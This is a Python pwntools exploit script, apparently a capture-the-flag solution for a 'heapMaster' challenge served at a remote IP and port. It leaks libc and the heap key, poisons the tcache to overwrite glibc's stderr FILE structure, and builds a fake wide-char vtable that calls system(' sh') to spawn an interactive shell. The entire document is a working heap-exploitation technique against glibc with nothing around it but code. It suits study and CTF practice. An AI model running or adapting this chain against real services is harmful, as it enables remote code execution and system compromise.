from pwn import *

context.binary = ELF("./heapMaster")
glibc = ELF("./libc.so.6")

HOST = "185.205.203.123"
PORT = 2004

io = remote(HOST, PORT)


def operation(opt, idx):
    io.sendlineafter(b'> ', str(opt).encode())
    io.sendlineafter(b'idx?: ', f"{idx}".encode())

def alloc(idx, length, content):
    operation(1, idx)
    io.sendlineafter(b'size?: ', f"{length}".encode())
    io.sendlineafter(b'data?: ', content)

def show(idx):
    operation(2, idx)

def free(idx):
    operation(3, idx)

def overwrite(idx, content):
    operation(4, idx)
    io.sendlineafter(b'new data?: ', content)


# ---------------------------
# Heap grooming
# ---------------------------

alloc(0, 2000, b'x')
alloc(1, 300, b'x')

# ---------------------------
# Leak libc from unsorted bin
# ---------------------------

free(0)
show(0)

io.recvuntil(b'meow: ')
arena_leak = u64(io.recv(8))

glibc.address = arena_leak - 2169632

log.success(f"libc base -> {hex(glibc.address)}")

stderr_struct = glibc.sym["_IO_2_1_stderr_"]

log.info(f"stderr struct -> {hex(stderr_struct)}")

# ---------------------------
# Leak heap pointer
# ---------------------------

free(1)
show(1)

io.recvuntil(b'meow: ')

heap_key = u64(io.recv(8)) << 12

log.success(f"heap key -> {hex(heap_key)}")

# ---------------------------
# Tcache poisoning
# ---------------------------

poisoned_fd = ((heap_key >> 12) ^ stderr_struct)

overwrite(1, p64(poisoned_fd))

# Consume poisoned entry
alloc(0, 300, b'x')

# ---------------------------
# Fake FILE structure
# ---------------------------

vtable_shift = 16
fake_wide = stderr_struct - 16

payload = flat(
    {
        0x00: b" sh\x00\x00\x00\x00",
        0x88: glibc.address + 2200000,
        0xA0: fake_wide,
        0xC0: p32(-1, sign="signed"),
        0xD0: stderr_struct + vtable_shift,
        0xD8: glibc.sym["_IO_wfile_jumps"],

        vtable_shift + 0x68: glibc.sym["system"],
    },
    filler=b"\x00"
)

# Overwrite stderr
alloc(0, 300, payload)

io.interactive()
